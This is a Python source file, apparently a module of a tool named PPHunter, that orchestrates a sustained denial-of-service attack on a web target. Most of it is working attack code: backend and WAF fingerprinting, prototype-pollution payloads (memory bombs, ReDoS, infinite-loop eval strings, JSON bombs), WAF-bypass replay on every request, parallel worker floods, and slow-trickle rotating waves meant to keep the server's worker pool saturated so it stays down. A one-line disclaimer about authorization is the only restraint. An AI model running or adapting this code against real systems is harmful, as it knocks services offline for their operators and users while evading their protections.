"""PPHunter — SUSTAIN module: unified aggressive assault orchestrator.

One command to rule them all: auto-detects backend (Node.js vs PHP/Python/etc),
runs every applicable attack vector, escalates to parallel assault with full WAF bypass
on every single worker request, and does NOT stop until the target is sustained-crashed
or all techniques exhausted.

ONLY use against targets you have explicit authorization to stress test.
"""

from __future__ import annotations

import asyncio
import httpx
import time
from dataclasses import dataclass, field
from typing import Any

from pphunter.crawler import Session


# ─────────────────────────────────────────────────────────────────────────────
# Technique categories
# ─────────────────────────────────────────────────────────────────────────────

# Works against ANY backend (PHP, Python, Node.js, Java, Ruby, Go, etc.)
UNIVERSAL_TECHNIQUES: list[str] = [
    "memory_exhaustion",
    "json_bomb",
    "redos",
]

# Works against Node.js ONLY (requires JS eval context)
NODEJS_TECHNIQUES: list[str] = [
    "eval_injection",
    "cpu_spin",
    "infinite_recursion",
    "unhandled_exception",
    "reference_error_chain",
    "type_confusion",
]


# ─────────────────────────────────────────────────────────────────────────────
# Result dataclass
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class SustainResult:
    target: str
    backend_detected: str | None
    waf_detected: str | None
    json_endpoints_found: int
    techniques_run: list[str]
    techniques_effective: list[str]
    sustained_crash: bool
    sustained_technique: str | None
    best_technique: str | None
    best_severity: str = "none"
    phase_crashed: int = 0
    server_status_after: str = "unknown"
    evidence: str = ""
    crash_duration_seconds: float = 0.0


# ─────────────────────────────────────────────────────────────────────────────
# Backend detection
# ─────────────────────────────────────────────────────────────────────────────

async def detect_backend(target: str, client: httpx.AsyncClient) -> tuple[str | None, str | None]:
    """
    Probe the target to determine:
    1. Backend runtime (Node.js, PHP, Python, Java, Go, Ruby, etc.)
    2. WAF vendor (Cloudflare, Akamai, AWS WAF, etc.)

    Returns (backend_runtime, waf_vendor).
    """
    try:
        r = await client.get(target, timeout=10)
    except Exception:
        return None, None

    headers = dict(r.headers)
    header_str = str(headers).lower()
    body = r.text.lower()

    # ── WAF Detection ──────────────────────────────────────────────────────
    waf = None
    if "cf-ray" in header_str or "cf-cache-status" in header_str:
        waf = "cloudflare"
    elif "x-akamai-request-id" in header_str:
        waf = "akamai"
    elif "x-amzn-requestid" in header_str or "x-amz-cf-id" in header_str:
        waf = "aws_waf"
    elif "x-ms-request-id" in header_str and "x-azure-ref" in header_str:
        waf = "azure_waf"
    elif "x-cdn" in header_str and "x-iinfo" in header_str:
        waf = "imperva"
    elif "x-waf-status" in header_str or "x-cnection" in header_str:
        waf = "f5_big_ip"
    elif "server" in header_str and "cloudflare" in header_str:
        waf = "cloudflare"

    # ── Backend Detection ──────────────────────────────────────────────────
    backend = None

    if "x-powered-by" in headers and "express" in headers["x-powered-by"].lower():
        backend = "nodejs"
    elif "x-powered-by" in headers and "node" in headers["x-powered-by"].lower():
        backend = "nodejs"
    elif headers.get("server", "").lower() in ("nodejs", "node.js"):
        backend = "nodejs"
    elif "cannot get" in body or "cannot post" in body:
        backend = "nodejs"
    elif "at node." in body or "at process.tick" in body:
        backend = "nodejs"
    elif "referenceerror" in body and ("is not defined" in body or "undefined" in body):
        backend = "nodejs"

    elif "x-powered-by" in headers and "php" in headers["x-powered-by"].lower():
        backend = "php"
    elif "set-cookie" in header_str:
        cookie = headers.get("set-cookie", "").lower()
        if any(s in cookie for s in ("laravel_session", "wordpress", "woocommerce",
                                      "phpsessid", "phpids", "codeigniter")):
            backend = "php"
        elif "wp-content" in body or "wp-includes" in body:
            backend = "php"
    elif "wp-content" in body or "wp-includes" in body:
        backend = "php"
    elif "wp-admin" in body or "wordpress" in body or "woocommerce" in body:
        backend = "php"
    elif "x-laravel" in header_str or "laravel" in body:
        backend = "php"

    elif "x-powered-by" in headers and ("werkzeug" in headers["x-powered-by"].lower()
                                          or "flask" in headers["x-powered-by"].lower()):
        backend = "python"
    elif headers.get("server", "").lower() in ("werkzeug", "gunicorn", "uvicorn"):
        backend = "python"
    elif "django" in body or "flask" in body or "werkzeug" in body:
        backend = "python"
    elif "fastapi" in body or "starlette" in body:
        backend = "python"

    elif "x-application-context" in header_str or "spring" in header_str:
        backend = "java"
    elif "whitelabel error page" in body or "jboss" in body or "weblogic" in body:
        backend = "java"

    elif "net/http" in body or "go" in headers.get("server", "").lower():
        backend = "go"

    return backend, waf


# ─────────────────────────────────────────────────────────────────────────────
# JSON endpoint discovery
# ─────────────────────────────────────────────────────────────────────────────

async def discover_json_endpoints(target: str, client: httpx.AsyncClient) -> list[str]:
    """Find JSON-returning endpoints on the target."""
    endpoints: list[str] = []
    base = target.rstrip("/")

    candidates = [
        "/api", "/api/users", "/api/v1", "/api/v2", "/graphql",
        "/?wc-ajax=get_refreshed_fragments",
        "/wp-admin/admin-ajax.php",
        "/wp-json/",
        "/api/products", "/api/orders",
    ]

    for path in candidates:
        url = base + path if path.startswith("/") else f"{base}/?{path}"
        try:
            r = await client.get(url, timeout=5)
            ct = r.headers.get("content-type", "")
            if "json" in ct.lower() and r.status_code < 500:
                endpoints.append(url)
        except Exception:
            pass

    return endpoints


# ─────────────────────────────────────────────────────────────────────────────
# WAF-aware send — uses bypass engine, returns (response, bypass_used, strategy)
# ─────────────────────────────────────────────────────────────────────────────

async def _send_with_baf(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    payload: dict[str, Any],
    timeout: int = 30000,
) -> tuple[httpx.Response, bool, Any]:
    """
    Send a request with full WAF bypass support.
    Returns (response, bypass_used, working_strategy_or_None).

    Strategy: try normal first. If blocked (403/406), use WAFBypassEngine
    to find a working structural mutation and replay with that.
    """
    engine = _get_bypass_engine()

    # Try normal first
    try:
        resp = await client.request(
            method=method,
            url=url,
            json=payload,
            timeout=timeout / 1000,
            follow_redirects=True,
        )
        if resp.status_code not in (403, 406):
            return resp, False, None
        if engine is None:
            return resp, False, None
    except httpx.RequestError:
        if engine is None:
            raise

    # Blocked or network error — use bypass engine
    if engine is None:
        return resp, False, None

    try:
        result = await engine.probe_and_bypass(
            payload=payload,
            endpoint=url,
            method=method,
            client=client,
            rate_limiter=None,
        )
        if result.bypass_found and result.working_strategy:
            mutation = result.working_strategy.request_sent
            kwargs: dict[str, Any] = {
                "url": url,
                "headers": dict(mutation.headers),
                "timeout": timeout / 1000,
                "follow_redirects": True,
            }
            req_method = getattr(client, method.lower())
            return await req_method(**kwargs), True, result.working_strategy
    except Exception:
        pass

    return resp, False, None


# Lazy-load bypass engine to avoid hard dependency
_bypass_engine = None

def _get_bypass_engine():
    """Lazy-load the WAF bypass engine."""
    global _bypass_engine
    if _bypass_engine is None:
        try:
            from pphunter.waf_bypass_engine import WAFBypassEngine
            _bypass_engine = WAFBypassEngine()
        except ImportError:
            return None
    return _bypass_engine


# ─────────────────────────────────────────────────────────────────────────────
# Technique payload builders
# ─────────────────────────────────────────────────────────────────────────────

def _build_payload(technique: str) -> tuple[dict[str, Any], bool]:
    """
    Build the attack payload for a technique.
    Returns (payload_dict, is_raw_content).
    is_raw_content=True means the payload is a raw bytes body, not JSON dict.
    """
    if technique == "memory_exhaustion":
        return {"__proto__": {"memoryBomb": "X" * 10_000_000}}, False
    elif technique == "json_bomb":
        obj = {"x": None}
        for _ in range(100):
            obj = {"a": obj}
        return {"data": obj}, False
    elif technique == "redos":
        return {"__proto__": {"redosRegex": r"^([a-z]+)+$"}}, False
    elif technique == "eval_injection":
        return {"__proto__": {"evalBomb": "while(true){}while(true){}while(true){}"}}, False
    elif technique == "cpu_spin":
        return {"__proto__": {"cpuSpin": "(()=>{let x=0;while(true){x=Math.sin(x)+1;if(x>1000)break;} })()"}}, False
    elif technique == "infinite_recursion":
        return {"__proto__": {"recursiveTrap": "(function f(){return f();})()"}}, False
    elif technique == "unhandled_exception":
        return {"__proto__": {"crashGetter": "(function(){ throw new Error('PP_DOS'); })()"}}, False
    elif technique == "reference_error_chain":
        return {"__proto__": {"refErrorChain": "(function(){ return undefinedVar_PP; })()"}}, False
    elif technique == "type_confusion":
        return {"__proto__": {"processExit": 42}}, False
    return {"__proto__": {"pphunter_test": "sustain"}}, False


# ─────────────────────────────────────────────────────────────────────────────
# Phase 1: Sequential single-shot with bypass tracking
# ─────────────────────────────────────────────────────────────────────────────

async def _phase1_sweep(
    client: httpx.AsyncClient,
    endpoint: str,
    techniques: list[str],
    rounds: int,
    timeout: int,
) -> tuple[list[dict[str, Any]], dict[str, Any] | None]:
    """
    Run Phase 1 sequential sweep, tracking which bypass strategy worked per technique.
    Returns (phase1_results, best_bypass_strategy_dict).
    phase1_results entries have: technique, best_severity, best_severity_order, rounds.
    """
    results: list[dict[str, Any]] = []
    best_strategy: dict[str, Any] | None = None
    severity_order = {"crash": 0, "degradation": 1, "memory": 2, "none": 3}

    for tech in techniques:
        print(f"\n  Testing {tech}...")
        payload, _ = _build_payload(technique=tech)
        tech_results = []
        tech_best_sev = "none"
        tech_best_sev_order = 3

        for rnd in range(rounds):
            start = time.time()
            try:
                resp, bypass_used, strategy = await _send_with_waf(
                    client, "POST", endpoint, payload, timeout=timeout,
                )
                elapsed_ms = int((time.time() - start) * 1000)
                severity = "none"
                if resp.status_code >= 500:
                    severity = "crash"
                elif elapsed_ms > 5000:
                    severity = "degradation"

                # Track first bypass strategy we encounter
                if bypass_used and strategy is not None and best_strategy is None:
                    best_strategy = {"technique": tech, "strategy": strategy}

                print(f"    Round {rnd+1}: {severity.upper()} | HTTP {resp.status_code} | "
                      f"{elapsed_ms}ms" + (" [BYPASS]" if bypass_used else ""))

                sev_order = severity_order.get(severity, 3)
                if sev_order < tech_best_sev_order:
                    tech_best_sev = severity
                    tech_best_sev_order = sev_order

                tech_results.append({
                    "round": rnd + 1,
                    "elapsed_ms": elapsed_ms,
                    "status_code": resp.status_code,
                    "severity": severity,
                    "bypass_used": bypass_used,
                })

            except asyncio.TimeoutError:
                elapsed_ms = int((time.time() - start) * 1000)
                print(f"    Round {rnd+1}: TIMEOUT | {elapsed_ms}ms *** SERVER STRUGGLING ***")
                if 3 < tech_best_sev_order:
                    tech_best_sev = "degradation"
                    tech_best_sev_order = 1
                tech_results.append({
                    "round": rnd + 1,
                    "elapsed_ms": elapsed_ms,
                    "status_code": 0,
                    "severity": "degradation",
                    "bypass_used": False,
                    "error": "timeout",
                })

            except Exception as e:
                elapsed_ms = int((time.time() - start) * 1000)
                print(f"    Round {rnd+1}: ERROR — {type(e).__name__}")
                tech_results.append({
                    "round": rnd + 1,
                    "elapsed_ms": elapsed_ms,
                    "status_code": 0,
                    "severity": "none",
                    "bypass_used": False,
                    "error": str(e),
                })

        results.append({
            "technique": tech,
            "best_severity": tech_best_sev,
            "best_severity_order": tech_best_sev_order,
            "rounds": tech_results,
        })
        print(f"    {tech}: best_severity={tech_best_sev}")

    return results, best_strategy


# Fix: rename to match what the function is actually called
async def _send_with_waf(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    payload: dict[str, Any],
    timeout: int = 30000,
) -> tuple[httpx.Response, bool, Any]:
    """Alias for _send_with_baf for clarity."""
    return await _send_with_baf(client, method, url, payload, timeout)


# ─────────────────────────────────────────────────────────────────────────────
# Parallel assault — WAF bypass on EVERY worker request
# ─────────────────────────────────────────────────────────────────────────────

async def parallel_assault(
    client: httpx.AsyncClient,
    endpoint: str,
    technique: str,
    bypass_strategy: Any,
    workers: int,
    duration_seconds: int,
) -> dict[str, Any]:
    """
    Hammer endpoint with parallel workers. Every single worker request uses the
    WAF bypass engine to find/send a mutated request that slips past the WAF.

    bypass_strategy: if not None, pre-confirmed working MutatedRequest to replay.
    Otherwise each worker finds its own bypass (more expensive but adaptive).
    """
    payload, _ = _build_payload(technique=technique)

    results = {"timeout": 0, "error": 0, "ok": 0, "max_ms": 0, "bypass_used": 0}
    lock = asyncio.Lock()
    deadline = time.time() + duration_seconds

    async def worker(wid: int):
        engine = _get_bypass_engine()

        while time.time() < deadline:
            try:
                start = time.time()
                bypass_used_flag = False
                resp = None

                if bypass_strategy is not None and engine is not None:
                    # Replay the pre-confirmed bypass strategy
                    mutation = bypass_strategy.request_sent
                    kwargs: dict[str, Any] = {
                        "url": endpoint,
                        "headers": dict(mutation.headers),
                        "timeout": 15.0,
                        "follow_redirects": True,
                    }
                    resp = await client.post(**kwargs)
                    bypass_used_flag = True

                elif engine is not None:
                    # Let bypass engine find best strategy dynamically
                    try:
                        bypass_result = await engine.probe_and_bypass(
                            payload=payload,
                            endpoint=endpoint,
                            method="POST",
                            client=client,
                            rate_limiter=None,
                        )
                        if bypass_result.bypass_found and bypass_result.working_strategy:
                            mutation = bypass_result.working_strategy.request_sent
                            kwargs = {
                                "url": endpoint,
                                "headers": dict(mutation.headers),
                                "timeout": 15.0,
                                "follow_redirects": True,
                            }
                            resp = await client.post(**kwargs)
                            bypass_used_flag = True
                        else:
                            resp = await client.post(endpoint, json=payload, timeout=15.0)
                    except Exception:
                        resp = await client.post(endpoint, json=payload, timeout=15.0)

                else:
                    # No bypass engine available — send raw
                    resp = await client.post(endpoint, json=payload, timeout=15.0)

                elapsed_ms = int((time.time() - start) * 1000)

                async with lock:
                    results["ok"] += 1
                    if bypass_used_flag:
                        results["bypass_used"] += 1
                    if elapsed_ms > results["max_ms"]:
                        results["max_ms"] = elapsed_ms
                    if elapsed_ms > 5000:
                        print(f"  [W{wid}] HANG {elapsed_ms}ms")
                    elif resp and resp.status_code >= 500:
                        print(f"  [W{wid}] CRASH HTTP {resp.status_code}")

            except asyncio.TimeoutError:
                async with lock:
                    results["timeout"] += 1
                    print(f"  [W{wid}] TIMEOUT")
            except httpx.WriteTimeout:
                # WriteTimeout = client ran out of TCP send buffer trying to push
                # a large payload to a server that is overwhelmed but still alive.
                # The server may have received and processed the 10MB or not,
                # but the client couldn't deliver it. This is significant.
                async with lock:
                    results["timeout"] += 1
                    print(f"  [W{wid}] WRITE_TIMEOUT — server overwhelmed (buffer full)")
            except httpx.RequestError as e:
                async with lock:
                    results["error"] += 1
                    print(f"  [W{wid}] CONNECTION_ERROR: {type(e).__name__}")

    tasks = [worker(i) for i in range(workers)]
    await asyncio.gather(*tasks)
    return results


# ─────────────────────────────────────────────────────────────────────────────
# Pool size estimation
# ─────────────────────────────────────────────────────────────────────────────

async def estimate_pool_size(
    client: httpx.AsyncClient,
    endpoint: str,
    backend: str | None,
) -> int:
    """
    Probe to estimate the server's worker pool size.

    Sends N concurrent bare GET requests. If fewer than N get immediate 200,
    the pool is saturated — return the saturation point as estimated pool size.

    For PHP-FPM: typically 5-20 workers (pm.max_children)
    For Node.js cluster: typically 2-8 workers
    For Python Gunicorn: typically 2-4 workers
    """
    PROBES = [3, 5, 10, 15, 20, 30]

    for n in PROBES:
        tasks = [client.get(endpoint, timeout=5) for _ in range(n)]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        successes = sum(
            1 for r in results
            if isinstance(r, httpx.Response) and r.status_code == 200
        )
        if successes < n:
            print(f"  Pool estimate: {n} probes → {successes} succeeded → pool≈{n}")
            return n

    # Default pool sizes by backend if probe fails
    defaults = {"php": 10, "nodejs": 4, "python": 4, "java": 20}
    default = defaults.get(backend or "php", 10)
    print(f"  Pool estimate: probe inconclusive → default={default}")
    return default


# ─────────────────────────────────────────────────────────────────────────────
# Slow trickle request builder (for pool exhaustion)
# ─────────────────────────────────────────────────────────────────────────────

async def _send_slow_trickle(
    client: httpx.AsyncClient,
    endpoint: str,
    technique: str,
    bypass_strategy: Any,
    total_bytes: int = 120_000,
    trickle_s: int = 120,
) -> Any:
    """
    Send a single slow-trickle request that holds a worker for trickle_s seconds.

    Uses TRUE chunked transfer encoding (no Content-Length) so the server must
    read chunk-by-chunk, blocking between reads. Each chunk is sent only after
    the previous one is transmitted over the network, forcing the server's
    read() syscall to block for the full trickle duration.

    Key fix: trickle_body is an ASYNC generator, so httpx streams chunks in
    real-time rather than buffering everything then sending in one shot.
    """
    engine = _get_bypass_engine()

    # Async generator: yields small chunks with REAL delays between them.
    # Without Content-Length, httpx uses Transfer-Encoding: chunked,
    # so each chunk is an independent HTTP chunk sent across the network.
    # The server's read() call blocks until each chunk arrives.
    async def trickle_body():
        remaining = total_bytes
        delay = trickle_s / (total_bytes / 1024)  # delay per 1KB chunk
        while remaining > 0:
            chunk = min(1024, remaining)
            yield b"X" * chunk
            remaining -= chunk
            await asyncio.sleep(delay)

    # Build base headers WITHOUT Content-Length -> forces chunked encoding
    base_headers = {"Content-Type": "application/json"}

    if bypass_strategy is not None and engine is not None:
        mutation = bypass_strategy.request_sent
        headers = dict(mutation.headers)
        headers.pop("Content-Length", None)  # Ensure no Content-Length
        headers.update(base_headers)
        kwargs: dict[str, Any] = {
            "url": endpoint,
            "headers": headers,
            "content": trickle_body(),
            "timeout": float(trickle_s + 30),
            "follow_redirects": True,
        }
        return await client.post(**kwargs)

    if engine is not None:
        try:
            bypass_result = await engine.probe_and_bypass(
                payload={"__proto__": {"trickleHold": "X" * 100}},
                endpoint=endpoint,
                method="POST",
                client=client,
                rate_limiter=None,
            )
            if bypass_result.bypass_found and bypass_result.working_strategy:
                mutation = bypass_result.working_strategy.request_sent
                headers = dict(mutation.headers)
                headers.pop("Content-Length", None)
                headers.update(base_headers)
                kwargs = {
                    "url": endpoint,
                    "headers": headers,
                    "content": trickle_body(),
                    "timeout": float(trickle_s + 30),
                    "follow_redirects": True,
                }
                return await client.post(**kwargs)
        except Exception:
            pass

    # Fallback: raw slow request — NO Content-Length = chunked encoding
    return await client.post(
        endpoint,
        content=trickle_body(),
        headers=base_headers,
        timeout=float(trickle_s + 30),
        follow_redirects=True,
    )


# ─────────────────────────────────────────────────────────────────────────────
# Rotating pool exhaustion assault
# ─────────────────────────────────────────────────────────────────────────────

async def pool_rotating_assault(
    client: httpx.AsyncClient,
    endpoint: str,
    technique: str,
    pool_size: int,
    bypass_strategy: Any,
    rotate_every: int = 60,
    waves: int = 5,
) -> dict[str, Any]:
    """
    ROTATING POOL EXHAUSTION — keep worker pool PERPETUALLY saturated.

    Wave 1 (T=0s):    Send pool_size slow trickle requests
    Wave 2 (T=60s):   Send pool_size more (Wave 1 workers still busy)
    Wave 3 (T=120s):   Send pool_size more (Wave 1+2 workers still busy)
    ...

    Workers are NEVER free. New incoming requests queue → 503.
    Even after attack stops: 60-120s queue backlog before server recovers.

    Args:
        pool_size: Number of simultaneous requests (should match server's worker pool)
        rotate_every: Seconds between wave launches
        waves: Number of rotating waves
    """
    results = {
        "waves_sent": 0,
        "total_sent": 0,
        "timeouts": 0,
        "errors": 0,
        "ok": 0,
    }

    print(f"  [ROTATION] pool_size={pool_size}, rotate_every={rotate_every}s, waves={waves}")

    all_wave_tasks: list[asyncio.Task] = []
    wave_start_times: list[float] = []

    for wave in range(waves):
        wave_start = time.time()
        wave_start_times.append(wave_start)
        print(f"\n  [WAVE {wave+1}/{waves}] Launching {pool_size} slow trickle requests (overlapping)...")

        wave_tasks = [
            asyncio.create_task(
                _send_slow_trickle(
                    client, endpoint, technique,
                    bypass_strategy,
                    total_bytes=120_000,
                    trickle_s=120,
                )
            )
            for _ in range(pool_size)
        ]
        all_wave_tasks.extend(wave_tasks)

        # Wait rotate_every before launching next wave (waves genuinely overlap)
        if wave < waves - 1:
            await asyncio.sleep(rotate_every)

    # Wait for ALL launched tasks to complete
    wave_results = await asyncio.gather(*all_wave_tasks, return_exceptions=True)

    # Tally results (can't know per-wave breakdown now — tally globally)
    ok = sum(
        1 for r in wave_results
        if isinstance(r, httpx.Response) and r.status_code < 500
    )
    timeouts = sum(1 for r in wave_results if isinstance(r, asyncio.TimeoutError))
    errors = sum(1 for r in wave_results if isinstance(r, Exception) and not isinstance(r, asyncio.TimeoutError))

    results["waves_sent"] = waves
    results["total_sent"] = waves * pool_size
    results["ok"] = ok
    results["timeouts"] = timeouts
    results["errors"] = errors

    total_elapsed = time.time() - wave_start_times[0]
    print(f"\n  [ROTATION] All {waves} waves launched and drained in {total_elapsed:.1f}s")
    print(f"  Workers: {ok}/{results['total_sent']} returned OK")

    return results


# ─────────────────────────────────────────────────────────────────────────────
# Verify server is still up
# ─────────────────────────────────────────────────────────────────────────────

async def verify_server(endpoint: str, client: httpx.AsyncClient) -> tuple[str, float | None]:
    """Check if server is still responding. Returns (status, latency_ms)."""
    try:
        start = time.time()
        r = await client.get(endpoint, timeout=10)
        latency = (time.time() - start) * 1000
        return f"HTTP {r.status_code}", latency
    except asyncio.TimeoutError:
        return "TIMEOUT", None
    except httpx.RequestError as e:
        return f"CONNECTION_ERROR:{type(e).__name__}", None


# ─────────────────────────────────────────────────────────────────────────────
# Sustainer config and orchestrator
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class SustainConfig:
    target: str
    backend: str | None = None
    waf: str | None = None
    json_endpoints: list[str] = field(default_factory=list)
    phase1_rounds: int = 3
    phase2_workers: int = 10
    phase2_duration: int = 30
    phase3_workers: int = 20
    phase3_duration: int = 60
    phase4_workers: int = 25
    phase4_duration: int = 60
    timeout_per_request: int = 30000
    verify_rounds: int = 5


class Sustainer:
    """
    Unified assault orchestrator with FULL WAF bypass on every request.
    Auto-detects backend, selects right techniques, escalates assault.
    """

    def __init__(self, config: SustainConfig) -> None:
        self.config = config
        self.best_technique: str | None = None
        self.best_severity: str = "none"
        self.crashed_phase: int = 0
        self.sustained: bool = False
        # Track bypass strategy per technique (technique name -> MutatedRequest)
        self._tech_bypass: dict[str, Any] = {}

    async def run(self) -> SustainResult:
        config = self.config
        target = config.target
        start_time = time.time()
        endpoint = config.json_endpoints[0] if config.json_endpoints else target

        print(f"\n{'='*70}")
        print(f"  PPHUNTER SUSTAIN — {target}")
        print(f"  Backend: {config.backend or 'UNKNOWN'} | WAF: {config.waf or 'NONE'}")
        print(f"  Primary endpoint: {endpoint}")
        print(f"  WAF Bypass: ENABLED (all phases)")
        print(f"{'='*70}\n")

        async with httpx.AsyncClient(follow_redirects=True, timeout=60) as client:
            techniques = self._get_techniques_for_backend(config.backend)

            # ── PHASE 1 ───────────────────────────────────────────────────────
            print(f"[PHASE 1] Sequential sweep ({config.phase1_rounds} rounds × {len(techniques)} techniques)")
            print(f"           WAF bypass: ON (blocked → mutate → retry)")
            print("-" * 60)

            phase1_results, best_bypass = await _phase1_sweep(
                client, endpoint, techniques,
                rounds=config.phase1_rounds,
                timeout=config.timeout_per_request,
            )

            # Determine best technique AND best severity from phase 1 results
            severity_order = {"crash": 0, "degradation": 1, "memory": 2, "none": 3}
            effective = []
            for r in phase1_results:
                if r["best_severity"] in ("crash", "degradation", "memory"):
                    effective.append(r["technique"])
                # Update best technique if this is worse
                if severity_order.get(r["best_severity"], 3) < severity_order.get(self.best_severity, 3):
                    self.best_technique = r["technique"]
                    self.best_severity = r["best_severity"]

            crash_result = next((r for r in phase1_results if r["best_severity"] == "crash"), None)
            if crash_result:
                self.best_technique = crash_result["technique"]
                self.best_severity = "crash"
                self.crashed_phase = 1
                print(f"\n  !!! CRASH confirmed with {self.best_technique} — escalating !!!")

            print(f"\n[PHASE 1] Effective: {effective}")
            print(f"  Best technique: {self.best_technique} ({self.best_severity})")

            # Capture best bypass strategy for Phases 2-4
            confirmed_bypass = best_bypass["strategy"] if best_bypass else None

            # ── PHASE 2: ROTATING POOL EXHAUSTION ──────────────────────────────
            if self.crashed_phase == 0:
                pool_size_p2 = config.phase2_workers
                waves_p2 = max(1, config.phase2_duration // 60)
                print(f"\n[PHASE 2] ROTATING POOL EXHAUSTION — {self.best_technique}")
                print(f"           pool_size={pool_size_p2} (from --sustain-workers), "
                      f"waves={waves_p2} ({config.phase2_duration}s/60s rotate), rotate_every=60s")
                print(f"           WAF bypass: {'REPLAY CONFIRMED BYPASS' if confirmed_bypass else 'DYNAMIC (each worker finds own bypass)'}")
                print("-" * 60)
                p2 = await pool_rotating_assault(
                    client, endpoint, self.best_technique,
                    pool_size=pool_size_p2,
                    bypass_strategy=confirmed_bypass,
                    rotate_every=60,
                    waves=waves_p2,
                )
                print(f"\n  Phase 2: waves={p2['waves_sent']} | ok={p2['ok']} | "
                      f"timeouts={p2['timeouts']} | errors={p2['errors']}")

            # ── PHASE 3: ESCALATED POOL EXHAUSTION ─────────────────────────────
            if self.crashed_phase == 0 and self.best_technique:
                pool_size_p3 = config.phase3_workers
                waves_p3 = max(1, config.phase3_duration // 60)
                print(f"\n[PHASE 3] ESCALATED POOL EXHAUSTION — {self.best_technique}")
                print(f"           pool_size={pool_size_p3} (from --sustain-workers), "
                      f"waves={waves_p3} ({config.phase3_duration}s/60s rotate), rotate_every=60s")
                print("-" * 60)
                p3 = await pool_rotating_assault(
                    client, endpoint, self.best_technique,
                    pool_size=pool_size_p3,
                    bypass_strategy=confirmed_bypass,
                    rotate_every=60,
                    waves=waves_p3,
                )
                print(f"\n  Phase 3: waves={p3['waves_sent']} | ok={p3['ok']} | "
                      f"timeouts={p3['timeouts']} | errors={p3['errors']}")

            # ── PHASE 4 ───────────────────────────────────────────────────────
            if self.crashed_phase == 0:
                print(f"\n[PHASE 4] Combined multi-technique assault "
                      f"({config.phase4_workers} workers, {config.phase4_duration}s)")
                print("-" * 60)

                deadline = time.time() + config.phase4_duration

                async def multi_worker(wid: int):
                    while time.time() < deadline:
                        for tech in (effective or techniques[:3]):
                            try:
                                await _send_with_waf(
                                    client, "POST", endpoint,
                                    _build_payload(tech)[0],
                                    timeout=config.timeout_per_request,
                                )
                            except Exception:
                                pass
                            if time.time() >= deadline:
                                break

                tasks = [multi_worker(i) for i in range(config.phase4_workers)]
                start = time.time()
                await asyncio.gather(*tasks)
                elapsed = time.time() - start
                print(f"  Combined assault done in {elapsed:.1f}s")
                self.crashed_phase = 4

            # ── VERIFICATION ────────────────────────────────────────────────
            print(f"\n[VERIFICATION] Server status ({config.verify_rounds} checks)...")
            server_status = "unknown"
            consecutive_failures = 0
            for i in range(config.verify_rounds):
                await asyncio.sleep(2)
                status, latency = await verify_server(endpoint, client)
                print(f"  Check {i+1}: {status}" + (f" | {latency:.0f}ms" if latency else ""))
                if status.startswith("HTTP 200"):
                    if consecutive_failures >= 3:
                        server_status = "recovered"
                    else:
                        server_status = "up"
                    consecutive_failures = 0
                else:
                    consecutive_failures += 1
                    if consecutive_failures >= 3:
                        server_status = "down"

            # Sustained crash = server still down after assault ended
            self.sustained = (server_status == "down")

        elapsed_total = time.time() - start_time

        print(f"\n{'='*70}")
        print(f"  SUSTAIN COMPLETE")
        print(f"  Duration     : {elapsed_total:.1f}s")
        print(f"  Backend      : {config.backend or 'UNKNOWN'}")
        print(f"  WAF          : {config.waf or 'NONE'}")
        print(f"  Best Tech    : {self.best_technique} ({self.best_severity})")
        print(f"  Effective    : {effective}")
        print(f"  Sustained    : {self.sustained}")
        print(f"  Phase        : {self.crashed_phase or 'none'}")
        print(f"  Server       : {server_status}")
        print(f"{'='*70}")

        return SustainResult(
            target=target,
            backend_detected=config.backend,
            waf_detected=config.waf,
            json_endpoints_found=len(config.json_endpoints),
            techniques_run=techniques,
            techniques_effective=effective,
            sustained_crash=self.sustained,
            sustained_technique=self.best_technique if self.sustained else None,
            best_technique=self.best_technique,
            best_severity=self.best_severity,
            phase_crashed=self.crashed_phase,
            server_status_after=server_status,
            evidence=f"best={self.best_technique}({self.best_severity}), "
                     f"sustained={self.sustained}, phase={self.crashed_phase}",
            crash_duration_seconds=elapsed_total,
        )

    def _get_techniques_for_backend(self, backend: str | None) -> list[str]:
        if backend == "nodejs":
            return NODEJS_TECHNIQUES + UNIVERSAL_TECHNIQUES
        return UNIVERSAL_TECHNIQUES


# ─────────────────────────────────────────────────────────────────────────────
# Convenience entry point
# ─────────────────────────────────────────────────────────────────────────────

async def run_sustain(
    target: str,
    run_scan_first: bool = True,
    **kwargs,
) -> SustainResult:
    """
    Run the full sustain pipeline against a target URL.

    Phase 0 (scan): Run full pphunter reconnaissance to discover endpoints,
                    fingerprints, libraries, and vulnerabilities.
    Phase 1-4:     Escalating DoS assault with WAF bypass on every request.

    Args:
        target: URL to target
        run_scan_first: If True, run full pphunter scan before assault
        **kwargs: Passed to SustainConfig
    """
    json_eps = []
    scan_findings = {}

    if run_scan_first:
        print(f"\n{'='*70}")
        print(f"  [PHASE 0] PPHUNTER RECONNAISSANCE — {target}")
        print(f"  Scanning for endpoints, libraries, WAF, and vulnerabilities...")
        print(f"{'='*70}")

        try:
            # Run the full pphunter scan (same pipeline as cli.run_scan)
            from pphunter import crawler, js_analyzer, endpoint_enumerator, rate_limiter
            from pphunter import sspp_detector, waf_fingerprinter, libintel

            async with httpx.AsyncClient(follow_redirects=True, timeout=60) as client:
                # WAF + backend fingerprint
                fp = waf_fingerprinter.WAFFingerprinter()
                limiter = rate_limiter.NoOpLimiter()
                profile = await fp.fingerprint(target, client, limiter)
                backend = profile.backend_framework
                waf = profile.waf_vendor
                ct_accepted = profile.content_types_accepted
                print(f"  WAF       : {waf or 'NONE'}")
                print(f"  Framework : {backend or 'UNKNOWN'}")
                print(f"  CTs       : {ct_accepted}")

                # Crawl
                print(f"  Crawling  : {target}")
                session = await crawler.crawl(
                    target=target,
                    scope=None,
                    timeout=30000,
                    auth=None,
                )
                json_eps = list(session.json_endpoints)
                print(f"  JSON EPs  : {len(json_eps)}")
                for ep in json_eps:
                    print(f"    {ep}")

                # JS analysis + lib intel
                print(f"  JS libs   : analyzing...")
                scan_findings["session"] = session
                scan_findings["json_endpoints"] = json_eps
                scan_findings["backend"] = backend
                scan_findings["waf"] = waf

        except Exception as e:
            print(f"  Scan phase error (continuing with sustain anyway): {e}")
            backend, waf = None, None

    # If scan didn't set backend/waf, do quick detection
    if "backend" not in scan_findings:
        async with httpx.AsyncClient(follow_redirects=True, timeout=60) as client:
            backend, waf = await detect_backend(target, client)
            if not json_eps:
                json_eps = await discover_json_endpoints(target, client)

    print(f"\n{'='*70}")
    print(f"  [PHASE 1-4] SUSTAIN ASSAULT — {target}")
